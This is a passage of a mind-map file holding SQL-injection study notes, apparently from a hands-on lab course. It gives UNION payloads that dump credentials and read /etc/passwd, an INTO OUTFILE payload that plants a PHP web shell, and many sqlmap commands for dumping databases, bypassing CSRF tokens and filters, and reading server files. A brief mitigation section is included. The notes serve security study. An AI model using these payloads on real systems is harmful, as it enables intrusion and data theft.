<node TEXT="cn&apos; UNION select 1, username, password, 4 from dev.credentials-- -" ID="ID_1550312899" CREATED="1796011517259" MODIFIED="1796011518690"/>
</node>
</node>
</node>
<node TEXT="Reading Files" ID="ID_1145346514" CREATED="1796013245657" MODIFIED="1796013247301">
<node TEXT="find current DB user" ID="ID_1119400765" CREATED="1796013450345" MODIFIED="1796013455880">
<node TEXT="SELECT USER()&#xa;SELECT CURRENT_USER()&#xa;SELECT user from mysql.user" ID="ID_579994099" CREATED="1796013484750" MODIFIED="1796013486018"/>
<node TEXT="cn&apos; UNION SELECT 1, user(), 3, 4-- -" ID="ID_1982956561" CREATED="1796013492470" MODIFIED="1796013493127"/>
<node TEXT="cn&apos; UNION SELECT 1, user, 3, 4 from mysql.user-- -" ID="ID_1538954824" CREATED="1796013504171" MODIFIED="1796013504696"/>
</node>
<node TEXT="User Privileges" ID="ID_744061759" CREATED="1796018164761" MODIFIED="1796018169313">
<node TEXT="test if we have super admin privileges" ID="ID_871496576" CREATED="1796018186344" MODIFIED="1796018187682">
<node TEXT="SELECT super_priv FROM mysql.user" ID="ID_47325590" CREATED="1796018193899" MODIFIED="1796018195172"/>
<node TEXT="cn&apos; UNION SELECT 1, super_priv, 3, 4 FROM mysql.user-- -" ID="ID_1250803494" CREATED="1796018220073" MODIFIED="1796018220721"/>
<node TEXT="cn&apos; UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user=&quot;root&quot;-- -" ID="ID_1844739130" CREATED="1796018276150" MODIFIED="1796018276662"/>
</node>
<node TEXT="cn&apos; UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges-- -" ID="ID_1475043626" CREATED="1796018326327" MODIFIED="1796018326936"/>
<node TEXT="cn&apos; UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee=&quot;&apos;root&apos;@&apos;localhost&apos;&quot;-- -" ID="ID_848732231" CREATED="1796018343644" MODIFIED="1796018344220"/>
</node>
<node TEXT="LOAD_FILE" ID="ID_1533505710" CREATED="1796018504447" MODIFIED="1796018506366">
<node TEXT="SELECT LOAD_FILE(&apos;/etc/passwd&apos;);" ID="ID_339713872" CREATED="1796018537991" MODIFIED="1796018539141"/>
<node TEXT="Note: We will only be able to read the file if the OS user running MySQL has enough privileges to read it." ID="ID_541484686" CREATED="1796018567595" MODIFIED="1796018569317"/>
<node TEXT="cn&apos; UNION SELECT 1, LOAD_FILE(&quot;/etc/passwd&quot;), 3, 4-- -" ID="ID_428251176" CREATED="1796018579014" MODIFIED="1796018580450"/>
</node>
</node>
<node TEXT="Writing Files" ID="ID_232632126" CREATED="1796019904632" MODIFIED="1796019905487">
<node TEXT="requirements for MySQL" ID="ID_1920876523" CREATED="1796020155738" MODIFIED="1796020167547">
<node TEXT="1. User with FILE privilege enabled&#xa;2. MySQL global secure_file_priv variable not enabled&#xa;3. Write access to the location we want to write to on the back-end server" ID="ID_790184359" CREATED="1796026067634" MODIFIED="1796026078277"/>
</node>
<node TEXT="secure_file_priv" ID="ID_743325678" CREATED="1796026090241" MODIFIED="1796026090892">
<node TEXT="used to determine where to read/write files from" ID="ID_636452020" CREATED="1796026099510" MODIFIED="1796026102111"/>
<node TEXT="empty value lets us read files from the entire file system" ID="ID_607712257" CREATED="1796028199223" MODIFIED="1796028199990"/>
<node TEXT="NULL means we cannot read/write from any directory" ID="ID_1945760893" CREATED="1796028222013" MODIFIED="1796028222465"/>
<node TEXT="MySQL uses /var/lib/mysql-files as the default folder" ID="ID_1067533368" CREATED="1796028247924" MODIFIED="1796028248991"/>
<node TEXT="MySQL" ID="ID_507179869" CREATED="1796028275515" MODIFIED="1796028282944">
<node TEXT="SHOW VARIABLES LIKE &apos;secure_file_priv&apos;;" ID="ID_763352421" CREATED="1796028288590" MODIFIED="1796028289877"/>
<node TEXT="SELECT variable_name, variable_value FROM information_schema.global_variables where variable_name=&quot;secure_file_priv&quot;" ID="ID_1139430171" CREATED="1796028493789" MODIFIED="1796028494413"/>
<node TEXT="cn&apos; UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name=&quot;secure_file_priv&quot;-- -" ID="ID_1176270843" CREATED="1796028510447" MODIFIED="1796028510918"/>
</node>
</node>
<node TEXT="SELECT INTO OUTFILE" ID="ID_1180091979" CREATED="1796028722213" MODIFIED="1796028723115">
<node TEXT="SELECT * from users INTO OUTFILE &apos;/tmp/credentials&apos;;" ID="ID_140867882" CREATED="1796028799449" MODIFIED="1796028801315"/>
<node TEXT="SELECT &apos;this is a test&apos; INTO OUTFILE &apos;/tmp/test.txt&apos;;" ID="ID_434650862" CREATED="1796028817032" MODIFIED="1796028817636"/>
<node TEXT="Tip: Advanced file exports utilize the &apos;FROM_BASE64(&quot;base64_data&quot;)&apos; function in order to be able to write long/advanced files, including binary data." ID="ID_646757887" CREATED="1796028852286" MODIFIED="1796028853316"/>
</node>
<node TEXT="Writing Files through SQL Injection" ID="ID_411115046" CREATED="1796028882475" MODIFIED="1796028883087">
<node TEXT="Note: To write a web shell, we must know the base web directory for the web server (i.e. web root). One way to find it is to use load_file to read the server configuration, like Apache&apos;s configuration found at /etc/apache2/apache2.conf, Nginx&apos;s configuration at /etc/nginx/nginx.conf, or IIS configuration at %WinDir%\System32\Inetsrv\Config\ApplicationHost.config" ID="ID_706872908" CREATED="1796090819844" MODIFIED="1796090821730">
<node TEXT="SecLists/Discovery/Web-Content&#xa;/default-web-root-directory-linux.txt" ID="ID_932788775" CREATED="1796090839068" MODIFIED="1796090841096"/>
<node TEXT="SecLists/Discovery/Web-Content&#xa;/default-web-root-directory-windows.txt" ID="ID_1065676149" CREATED="1796090841870" MODIFIED="1796090867554"/>
</node>
<node TEXT="cn&apos; union select 1,&apos;file written successfully!&apos;,3,4 into outfile &apos;/var/www/html/proof.txt&apos;-- -" ID="ID_901178204" CREATED="1796090992614" MODIFIED="1796090993867"/>
<node TEXT="cn&apos; union select &quot;&quot;,&apos;&lt;?php system($_REQUEST[0]); ?&gt;&apos;, &quot;&quot;, &quot;&quot; into outfile &apos;/var/www/html/shell.php&apos;-- -" ID="ID_72346011" CREATED="1796091177235" MODIFIED="1796091177966">
<node TEXT="http://SERVER_IP:PORT/shell.php?0=id" ID="ID_230439521" CREATED="1796091189005" MODIFIED="1796091190187"/>
</node>
</node>
</node>
<node TEXT="Mitigating" ID="ID_245381537" CREATED="1796103704569" MODIFIED="1796103705885">
<node TEXT="Input Sanitization" ID="ID_485524594" CREATED="1796103747931" MODIFIED="1796103749318">
<node TEXT="MySQL" ID="ID_1045082218" CREATED="1796106081933" MODIFIED="1796106087296">
<node TEXT="mysqli_real_escape_string()" ID="ID_1540680917" CREATED="1796106087391" MODIFIED="1796106088423">
<node TEXT="" ID="ID_917598265" CREATED="1796106091615" MODIFIED="1796106097572">
<hook URI="Screenshot%202026-12-01%20131945.png" SIZE="0.52724075" NAME="ExternalObject"/>
</node>
</node>
</node>
<node TEXT="PostgreSQL" ID="ID_196361296" CREATED="1796106109769" MODIFIED="1796106110293">
<node TEXT="pg_escape_string()" ID="ID_1100373915" CREATED="1796106115557" MODIFIED="1796106116522"/>
</node>
</node>
<node TEXT="Input Validation" ID="ID_1796874016" CREATED="1796106129380" MODIFIED="1796106129896">
<node TEXT="" ID="ID_476422207" CREATED="1796106845088" MODIFIED="1796106852259">
<hook URI="Screenshot%202026-12-01%20133359.png" SIZE="0.5076142" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="User Privileges" ID="ID_50857953" CREATED="1796106871328" MODIFIED="1796106871932">
<node TEXT="Superusers and users with administrative privileges should never be used with web applications" ID="ID_335795889" CREATED="1796106898632" MODIFIED="1796106899630"/>
<node TEXT="MariaDB [(none)]&gt; CREATE USER &apos;reader&apos;@&apos;localhost&apos;;&#xa;&#xa;MariaDB [(none)]&gt; GRANT SELECT ON ilfreight.ports TO &apos;reader&apos;@&apos;localhost&apos; IDENTIFIED BY &apos;p@ssw0Rd!!&apos;;" ID="ID_1234231841" CREATED="1796107023911" MODIFIED="1796107029945">
<node TEXT="grant only SELECT privileges on the ports table of ilfreight database for user &quot;reader&quot;" ID="ID_1849931729" CREATED="1796107190369" MODIFIED="1796107223834"/>
</node>
</node>
<node TEXT="Web Application Firewall" ID="ID_1226975786" CREATED="1796107357296" MODIFIED="1796107358482"/>
<node TEXT="Parameterized Queries" ID="ID_142780407" CREATED="1796107367743" MODIFIED="1796107368365">
<node TEXT="" ID="ID_1625414708" CREATED="1796107470074" MODIFIED="1796107478880">
<hook URI="Screenshot%202026-12-01%20134425.png" SIZE="0.62240666" NAME="ExternalObject"/>
</node>
</node>
</node>
</node>
<node TEXT="SQLMap" FOLDED="true" POSITION="bottom_or_right" ID="ID_582713549" CREATED="1796183344525" MODIFIED="1796183345600">
<edge COLOR="#7c0000"/>
<node TEXT="Installation" ID="ID_1406365626" CREATED="1796183370176" MODIFIED="1796183412380">
<node TEXT="sudo apt install sqlmap" ID="ID_1233708634" CREATED="1796183419575" MODIFIED="1796183420501"/>
<node TEXT="git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev" ID="ID_28600911" CREATED="1796183420838" MODIFIED="1796183428439"/>
</node>
<node TEXT="Supported SQL Types" ID="ID_1281609239" CREATED="1796183472906" MODIFIED="1796183479408">
<node TEXT="B: Boolean-based blind&#xa;E: Error-based&#xa;U: Union query-based&#xa;S: Stacked queries&#xa;T: Time-based blind&#xa;Q: Inline queries" ID="ID_833040637" CREATED="1796183479652" MODIFIED="1796183480619"/>
<node TEXT="Out-of-band SQL Injection" ID="ID_445657106" CREATED="1796195499059" MODIFIED="1796195499885">
<node TEXT="supports out-of-band SQLi through &quot;DNS exfiltration,&quot;" ID="ID_959549728" CREATED="1796195515658" MODIFIED="1796195516766"/>
</node>
</node>
<node TEXT="SQLMap on an HTTP Request" ID="ID_386760283" CREATED="1796269907137" MODIFIED="1796269908231">
<node TEXT="utilizing Copy as cURL feature from within the Network (Monitor) panel inside the Chrome, Edge, or Firefox Developer Tools" ID="ID_1796004806" CREATED="1796269948624" MODIFIED="1796269950018"/>
<node TEXT="pasting the clipboard content (Ctrl-V) into the command line, and changing the original command curl to sqlmap" ID="ID_1125813550" CREATED="1796272937922" MODIFIED="1796272938740"/>
<node TEXT="sqlmap &apos;http://www.example.com/?id=1&apos; -H &apos;User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:80.0) Gecko/20100101 Firefox/80.0&apos; -H &apos;Accept: image/webp,*/*&apos; -H &apos;Accept-Language: en-US,en;q=0.5&apos; --compressed -H &apos;Connection: keep-alive&apos; -H &apos;DNT: 1&apos;" ID="ID_1353901520" CREATED="1796272962748" MODIFIED="1796272963422"/>
<node TEXT="there has to be either a parameter value that could be assessed for SQLi vulnerability or specialized options/switches for automatic parameter finding (e.g. --crawl, --forms or -g)." ID="ID_1492548051" CREATED="1796273012935" MODIFIED="1796273013722"/>
</node>
<node TEXT="GET/POST Requests" ID="ID_1661909843" CREATED="1796273065580" MODIFIED="1796273066131">
<node TEXT="GET" ID="ID_1671440304" CREATED="1796273091987" MODIFIED="1796273094510">
<node TEXT="sqlmap -u &quot;http://www.example.com/vuln.php?id=1&quot; --batch --dump" ID="ID_1042958313" CREATED="1796273096823" MODIFIED="1796283596163"/>
</node>
<node TEXT="POST" ID="ID_249571522" CREATED="1796273121173" MODIFIED="1796273123004">
<node TEXT="sqlmap &apos;http://www.example.com/&apos; --data &apos;uid=1&amp;name=test&apos;" ID="ID_130538835" CREATED="1796273123388" MODIFIED="1796273124262"/>
<node TEXT="-p uid hoặc --data &apos;uid=1*&amp;name=test&apos;" ID="ID_548584249" CREATED="1796278452981" MODIFIED="1796278531590">
<node TEXT="narrow down the tests to only uid parameter" ID="ID_1672473392" CREATED="1796278473599" MODIFIED="1796278483728"/>
</node>
</node>
<node TEXT="-r" ID="ID_1698382516" CREATED="1796279066099" MODIFIED="1796279067082">
<node TEXT="input request file captured by Burp or browser" ID="ID_1821393372" CREATED="1796279069251" MODIFIED="1796279138495">
<node TEXT="click the request within Burp and choose Copy to file" ID="ID_1397681597" CREATED="1796279103897" MODIFIED="1796279105062"/>
<node TEXT="choosing the option Copy &gt; Copy Request Headers in browsers" ID="ID_930757090" CREATED="1796279123216" MODIFIED="1796279128231"/>
</node>
<node TEXT="sqlmap -r req.txt" ID="ID_421107454" CREATED="1796279156285" MODIFIED="1796279157527"/>
<node TEXT="Tip: similarly to the case with the &apos;--data&apos; option, within the saved request file, we can specify the parameter we want to inject in with an asterisk (*), such as &apos;/?id=*&apos;." ID="ID_397604199" CREATED="1796279221545" MODIFIED="1796279222432"/>
</node>
</node>
<node TEXT="Custom SQLMap Requests" ID="ID_1357054301" CREATED="1796279263852" MODIFIED="1796279264701">
<node TEXT="(session) cookie" ID="ID_1791239941" CREATED="1796279363024" MODIFIED="1796279365200">
<node TEXT="sqlmap ... --cookie=&apos;PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c&apos;" ID="ID_225008303" CREATED="1796279466228" MODIFIED="1796279467329"/>
<node TEXT="sqlmap ... -H=&apos;Cookie:PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c&apos;" ID="ID_645860268" CREATED="1796279474779" MODIFIED="1796279475198"/>
</node>
<node TEXT=" --host, --referer, -A/--user-agent,..." ID="ID_601879728" CREATED="1796279505467" MODIFIED="1796279511829"/>
<node TEXT="--random-agent" ID="ID_1604979929" CREATED="1796281355471" MODIFIED="1796281356310">
<node TEXT="randomly select a User-agent" ID="ID_715672869" CREATED="1796281411793" MODIFIED="1796281413171"/>
</node>
<node TEXT="--mobile" ID="ID_1820135327" CREATED="1796281679764" MODIFIED="1796281680805">
<node TEXT="used to imitate the smartphone" ID="ID_1815213683" CREATED="1796281690696" MODIFIED="1796281691870"/>
</node>
<node TEXT="it is possible to test the headers for the SQLi vulnerability" ID="ID_1633826151" CREATED="1796281768165" MODIFIED="1796281769072">
<node TEXT="--cookie=&quot;id=1*&quot;" ID="ID_1992097337" CREATED="1796281777215" MODIFIED="1796281778994"/>
</node>
<node TEXT="--method" ID="ID_749372099" CREATED="1796281805931" MODIFIED="1796281806481">
<node TEXT="sqlmap -u www.target.com --data=&apos;id=1&apos; --method PUT" ID="ID_1625168887" CREATED="1796281813383" MODIFIED="1796281814677"/>
</node>
</node>
<node TEXT="Custom HTTP Requests" ID="ID_1266190342" CREATED="1796282647122" MODIFIED="1796282647780">
<node TEXT=" JSON formatted" ID="ID_1472080731" CREATED="1796282669787" MODIFIED="1796282671065"/>
<node TEXT="HTTP requests" ID="ID_1167290485" CREATED="1796282680226" MODIFIED="1796282680658"/>
<node TEXT="sqlmap -r req.txt" ID="ID_96344832" CREATED="1796282689591" MODIFIED="1796282690369"/>
</node>
<node TEXT="Handling SQLMap Errors" ID="ID_1952094167" CREATED="1796286783620" MODIFIED="1796286784379">
<node TEXT="switch the --parse-errors, to parse the DBMS errors" ID="ID_1140059818" CREATED="1796286914018" MODIFIED="1796286915312"/>
<node TEXT="-t option stores the whole traffic content to an output file" ID="ID_1879319088" CREATED="1796286936713" MODIFIED="1796286937395">
<node TEXT="sqlmap -u &quot;http://www.target.com/vuln.php?id=1&quot; --batch -t /tmp/traffic.txt" ID="ID_806570513" CREATED="1796286949556" MODIFIED="1796286950699"/>
</node>
<node TEXT="Verbose Output" ID="ID_1102030843" CREATED="1796286967334" MODIFIED="1796286968015">
<node TEXT="sqlmap -u &quot;http://www.target.com/vuln.php?id=1&quot; -v 6 --batch" ID="ID_775858942" CREATED="1796286976269" MODIFIED="1796286977543"/>
</node>
<node TEXT="Using Proxy" ID="ID_1044513942" CREATED="1796287004263" MODIFIED="1796287005181">
<node TEXT="--proxy=&quot;http://127.0.0.1:8080&quot; (đẩy qua Burp proxy)" ID="ID_570808103" CREATED="1796287180737" MODIFIED="1796287193066"/>
</node>
</node>
<node TEXT="Attack Tuning" ID="ID_1018596408" CREATED="1796287234554" MODIFIED="1796287235253">
<node TEXT="Prefix/Suffix" ID="ID_1629086675" CREATED="1796289080694" MODIFIED="1796289081653">
<node TEXT="sqlmap -u &quot;www.example.com/?q=test&quot; --prefix=&quot;%&apos;))&quot; --suffix=&quot;-- -&quot;" ID="ID_1871664393" CREATED="1796289092022" MODIFIED="1796289092884"/>
<node TEXT="sqlmap -u &quot;http://154.57.164.82:37277/case6.php?col=id&quot; --batch --dump --prefix=&apos;`)&apos; --level=5 --risk=3 --no-cast" ID="ID_872037684" CREATED="1796362000708" MODIFIED="1796362001562"/>
</node>
<node TEXT="Level/Risk" ID="ID_698402618" CREATED="1796350094183" MODIFIED="1796350096208">
<node TEXT="--level (1-5, default 1)" ID="ID_1552617166" CREATED="1796350475338" MODIFIED="1796350476535">
<node TEXT="extends both vectors and boundaries (prefix/suffix) being used, based on their expectancy of success" ID="ID_648900505" CREATED="1796350633444" MODIFIED="1796350642909"/>
</node>
<node TEXT="--risk (1-3, default 1)" ID="ID_208857527" CREATED="1796350481622" MODIFIED="1796350482081">
<node TEXT="extends the used vector set based on their risk of causing problems at the target side" ID="ID_748002029" CREATED="1796350671250" MODIFIED="1796350672283"/>
</node>
<node TEXT="sqlmap -u www.example.com/?id=1 -v 3 --level=5" ID="ID_73947780" CREATED="1796350727517" MODIFIED="1796350729261">
<node TEXT="(use -v 3 to see every payloads)" ID="ID_994480946" CREATED="1796350729515" MODIFIED="1796350739725"/>
</node>
<node TEXT="sqlmap -u &quot;http://154.57.164.82:37277/case5.php?id=1&quot; -T flag5 --batch --dump --no-cast --level=5 --risk=3" ID="ID_387893041" CREATED="1796360579007" MODIFIED="1796360580324"/>
</node>
<node TEXT="Advanced Tuning" ID="ID_40264794" CREATED="1796351093763" MODIFIED="1796351094408">
<node TEXT="Status Codes" ID="ID_187716543" CREATED="1796351375496" MODIFIED="1796351376643">
<node TEXT="--code=200" ID="ID_664766837" CREATED="1796351489051" MODIFIED="1796351490261"/>
</node>
<node TEXT="content of the HTML tag &lt;title&gt;" ID="ID_1287995174" CREATED="1796351528760" MODIFIED="1796351549257">
<node TEXT="--titles" ID="ID_565752044" CREATED="1796351557129" MODIFIED="1796351558044"/>
</node>
<node TEXT="appearance of a certain string" ID="ID_1725919186" CREATED="1796351596074" MODIFIED="1796351605112">
<node TEXT="--string" ID="ID_1350967976" CREATED="1796351610488" MODIFIED="1796351612477"/>
</node>
<node TEXT="removes all HTML tags, bases the comparison only on the textual (i.e., visible) content" ID="ID_45001569" CREATED="1796351637618" MODIFIED="1796351694125">
<node TEXT="--text-only" ID="ID_777046182" CREATED="1796351702209" MODIFIED="1796351712715"/>
</node>
<node TEXT="technique to be used" ID="ID_989896646" CREATED="1796351754981" MODIFIED="1796351755923">
<node TEXT="-technique=BEU (B,E,U SQL types)" ID="ID_1130403662" CREATED="1796351773797" MODIFIED="1796351787000"/>
</node>
<node TEXT="UNION SQLi Tuning" ID="ID_1227055697" CREATED="1796351905503" MODIFIED="1796351906930">
<node TEXT="--union-cols" ID="ID_358266207" CREATED="1796351918427" MODIFIED="1796351919494">
<node TEXT="sqlmap -u &quot;http://154.57.164.79:33255/case7.php?id=1&quot; --batch --dump --union-cols=5 --no-cast" ID="ID_814778057" CREATED="1796365770681" MODIFIED="1796365772097"/>
</node>
<node TEXT="--union-char" ID="ID_1255127236" CREATED="1796351926961" MODIFIED="1796351927645"/>
<node TEXT="--union-from" ID="ID_1348802967" CREATED="1796352324475" MODIFIED="1796352325888"/>
</node>
</node>
</node>
<node TEXT="Database Enumeration" ID="ID_1497117172" CREATED="1796367805726" MODIFIED="1796367807020">
<node TEXT="SQLMap Data Exfiltration" ID="ID_1337901406" CREATED="1796367853948" MODIFIED="1796367855221">
<node TEXT="DB Data Enumeration" ID="ID_827153662" CREATED="1796537967122" MODIFIED="1796537968622">
<node TEXT="--hostname" ID="ID_614510999" CREATED="1796537994967" MODIFIED="1796537996475"/>
<node TEXT="--banner" ID="ID_1256408670" CREATED="1796538006991" MODIFIED="1796538010106">
<node TEXT="Database version banner" ID="ID_112739090" CREATED="1796538019943" MODIFIED="1796538021153"/>
</node>
<node TEXT="--current-user" ID="ID_330572342" CREATED="1796538035279" MODIFIED="1796538036713">
<node TEXT="Current user name" ID="ID_80672587" CREATED="1796538076687" MODIFIED="1796538077778"/>
</node>
<node TEXT="--current-db" ID="ID_1036222169" CREATED="1796538069207" MODIFIED="1796538069680">
<node TEXT="Current database name" ID="ID_1242599988" CREATED="1796538083758" MODIFIED="1796538085305"/>
</node>
<node TEXT="--is-dba" ID="ID_751400338" CREATED="1796542936143" MODIFIED="1796542936923">
<node TEXT="Checking if the current user has DBA (administrator) rights" ID="ID_156317727" CREATED="1796542945078" MODIFIED="1796542946130"/>
</node>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --banner --current-user --current-db --is-dba" ID="ID_495487258" CREATED="1796542964263" MODIFIED="1796542965178"/>
</node>
<node TEXT="Table Enumeration" ID="ID_1123866070" CREATED="1796543051246" MODIFIED="1796543051946">
<node TEXT="--tables" ID="ID_1138169620" CREATED="1796543087311" MODIFIED="1796543088786">
<node TEXT="retrieve table names" ID="ID_1546449909" CREATED="1796543104911" MODIFIED="1796543113041"/>
</node>
<node TEXT="-D" ID="ID_1541728255" CREATED="1796543122638" MODIFIED="1796543124802">
<node TEXT="specifying the DB name" ID="ID_1326704285" CREATED="1796543125375" MODIFIED="1796543126202"/>
</node>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --tables -D testdb" ID="ID_1555662092" CREATED="1796543139503" MODIFIED="1796543140024"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --dump -T users -D testdb" ID="ID_968687581" CREATED="1796543251654" MODIFIED="1796543253064"/>
</node>
<node TEXT="Table/Row Enumeration" ID="ID_788001463" CREATED="1796543405759" MODIFIED="1796543407497">
<node TEXT="-C" ID="ID_1311755948" CREATED="1796549397713" MODIFIED="1796549403571">
<node TEXT="specify the columns" ID="ID_1135675568" CREATED="1796549410631" MODIFIED="1796549412146"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --dump -T users -D testdb -C name,surname" ID="ID_1361275617" CREATED="1796549420711" MODIFIED="1796549422825"/>
</node>
<node TEXT="narrow down the rows" ID="ID_1585832402" CREATED="1796549442470" MODIFIED="1796549444178">
<node TEXT="--start" ID="ID_1387030260" CREATED="1796549450430" MODIFIED="1796549453913"/>
<node TEXT="--stop" ID="ID_982304876" CREATED="1796549454199" MODIFIED="1796549456017"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --dump -T users -D testdb --start=2 --stop=3" ID="ID_114151295" CREATED="1796549465414" MODIFIED="1796549465889"/>
</node>
</node>
<node TEXT="Conditional Enumeration" ID="ID_1996107607" CREATED="1796549533855" MODIFIED="1796549534560">
<node TEXT="--where" ID="ID_581588640" CREATED="1796549553494" MODIFIED="1796549554514"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --dump -T users -D testdb --where=&quot;name LIKE &apos;f%&apos;&quot;" ID="ID_1402610010" CREATED="1796549560742" MODIFIED="1796549561545"/>
</node>
<node TEXT="Full DB Enumeration" ID="ID_1699825201" CREATED="1796549568974" MODIFIED="1796549570297">
<node TEXT="--dump" ID="ID_794513932" CREATED="1796549588895" MODIFIED="1796549590216"/>
<node TEXT="--dump-all" ID="ID_1932208200" CREATED="1796549598070" MODIFIED="1796549599377"/>
<node TEXT="--exclude-sysdbs" ID="ID_657016140" CREATED="1796549616319" MODIFIED="1796549617464">
<node TEXT="skip the retrieval of content from system databases" ID="ID_272943560" CREATED="1796549625526" MODIFIED="1796549626928"/>
</node>
</node>
</node>
<node TEXT="DB Schema Enumeration" ID="ID_127042963" CREATED="1796553940998" MODIFIED="1796553943416">
<node TEXT="--schema" ID="ID_1100145341" CREATED="1796553950174" MODIFIED="1796553951712"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --schema" ID="ID_1847681799" CREATED="1796553957775" MODIFIED="1796553959225"/>
</node>
<node TEXT="Searching for Data" ID="ID_1516486258" CREATED="1796554066286" MODIFIED="1796554066969">
<node TEXT="--search" ID="ID_886445461" CREATED="1796575169094" MODIFIED="1796575175940">
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --search -T user" ID="ID_905965483" CREATED="1796575184070" MODIFIED="1796575185657">
<node TEXT="(all of the table names containing the keyword user)" ID="ID_682466543" CREATED="1796619639856" MODIFIED="1796619648378"/>
</node>
</node>
<node TEXT="search for all column names based on a specific keyword" ID="ID_689350261" CREATED="1796618011942" MODIFIED="1796618014033">
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --search -C keyword" ID="ID_349211712" CREATED="1796618057606" MODIFIED="1796618063656"/>
</node>
</node>
<node TEXT="DB Users Password Enumeration and Cracking" ID="ID_1951971204" CREATED="1796618217043" MODIFIED="1796618218266">
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --passwords --batch" ID="ID_1237635708" CREATED="1796618234800" MODIFIED="1796618236225"/>
<node TEXT="Tip: The &apos;--all&apos; switch in combination with the &apos;--batch&apos; switch, will automa(g)ically do the whole enumeration process on the target itself, and provide the entire enumeration details." ID="ID_790079654" CREATED="1796618293844" MODIFIED="1796618294556"/>
</node>
</node>
<node TEXT="Bypassing Web Application Protections" ID="ID_1323450188" CREATED="1796621509853" MODIFIED="1796621512103">
<node TEXT="Anti-CSRF Token Bypass" ID="ID_279887614" CREATED="1796621522339" MODIFIED="1796621542190">
<font BOLD="true"/>
<node TEXT="--csrf-token" ID="ID_519619669" CREATED="1796623094887" MODIFIED="1796623096746"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/&quot; --data=&quot;id=1&amp;csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE&quot; --csrf-token=&quot;csrf-token&quot;" ID="ID_668006439" CREATED="1796623264041" MODIFIED="1796623264615"/>
<node TEXT="sqlmap &apos;http://154.57.164.77:44978/case8.php&apos; --data &quot;id=1&amp;t0ken=Hpq7oNyIkLfilFQRAuCVxtbzGsYwsUjLMDKp2Rvw8Zc&quot; --csrf-token=&quot;t0ken&quot; --batch -T flag8 --dump --no-cast" ID="ID_58864081" CREATED="1796628500003" MODIFIED="1796628501479"/>
</node>
<node TEXT="Unique Value Bypass" ID="ID_1997485340" CREATED="1796623275122" MODIFIED="1796623275949">
<node TEXT="--randomize" ID="ID_25036568" CREATED="1796623314844" MODIFIED="1796623315915"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&amp;rp=29125&quot; --randomize=rp --batch" ID="ID_1098689926" CREATED="1796623410985" MODIFIED="1796623414814"/>
<node TEXT="sqlmap -u &quot;http://154.57.164.83:32416/case9.php?id=1&amp;uid=1745846037&quot; --randomize=uid --batch --dump --no-cast" ID="ID_1378430744" CREATED="1796652399143" MODIFIED="1796652400997"/>
</node>
<node TEXT="Calculated Parameter Bypass" ID="ID_1081185699" CREATED="1796623427588" MODIFIED="1796623429143">
<node TEXT="--random-agent" ID="ID_1330120512" CREATED="1796624019339" MODIFIED="1796624021040"/>
<node TEXT="sqlmap &quot;http://154.57.164.65:30371/case10.php&quot; --data &quot;id=1&quot; --random-agent --batch --dump -T flag10" ID="ID_1907940274" CREATED="1796741099573" MODIFIED="1796741101180"/>
</node>
<node TEXT="Tamper Scripts" ID="ID_349873551" CREATED="1796624043633" MODIFIED="1796624044587">
<node TEXT="Tamper scripts are a special kind of (Python) scripts written for modifying requests just before being sent to the target, in most cases to bypass some protection" ID="ID_432053400" CREATED="1796624056238" MODIFIED="1796624057286"/>
<node TEXT="Lists all script options: --list-tampers" ID="ID_702745759" CREATED="1796626848624" MODIFIED="1796626858374"/>
<node TEXT="e.g. --tamper=between" ID="ID_101790993" CREATED="1796693249590" MODIFIED="1796693251347">
<node TEXT="sqlmap &quot;http://154.57.164.65:30371/case11.php?id=1&quot; --tamper=between --batch --dump -T flag11" ID="ID_1758161397" CREATED="1796741142702" MODIFIED="1796741145309"/>
</node>
</node>
<node TEXT="Miscellaneous Bypasses" ID="ID_704394014" CREATED="1796626942322" MODIFIED="1796626943511">
<node TEXT="--chunked" ID="ID_960166116" CREATED="1796626954729" MODIFIED="1796626956324">
<node TEXT="which splits the POST request&apos;s body into &quot;chunks&quot;" ID="ID_889868446" CREATED="1796627094097" MODIFIED="1796627100154"/>
<node TEXT="Blacklisted SQL keywords are split between chunks" ID="ID_1536361290" CREATED="1796627116481" MODIFIED="1796627117540"/>
</node>
<node TEXT="HTTP parameter pollution" ID="ID_1766139895" CREATED="1796627177821" MODIFIED="1796627178752">
<node TEXT="?id=1&amp;id=UNION&amp;id=SELECT&amp;id=username,password&amp;id=FROM&amp;id=users..." ID="ID_296356377" CREATED="1796627202572" MODIFIED="1796627203859"/>
</node>
</node>
</node>
<node TEXT="OS Exploitation" ID="ID_1428918184" CREATED="1796693337848" MODIFIED="1796693338983">
<node TEXT="Checking for DBA Privileges" ID="ID_381777807" CREATED="1796693347917" MODIFIED="1796693348757">
<node TEXT="--is-dba" ID="ID_1030969430" CREATED="1796693358204" MODIFIED="1796693359417"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/case1.php?id=1&quot; --is-dba" ID="ID_558518131" CREATED="1796693368973" MODIFIED="1796693369823"/>
</node>
<node TEXT="Reading Local Files" ID="ID_178917198" CREATED="1796693402215" MODIFIED="1796693402911">
<node TEXT="--file-read" ID="ID_1914400762" CREATED="1796693411022" MODIFIED="1796693412312"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --file-read &quot;/etc/passwd&quot;" ID="ID_1437343038" CREATED="1796693419976" MODIFIED="1796693420554"/>
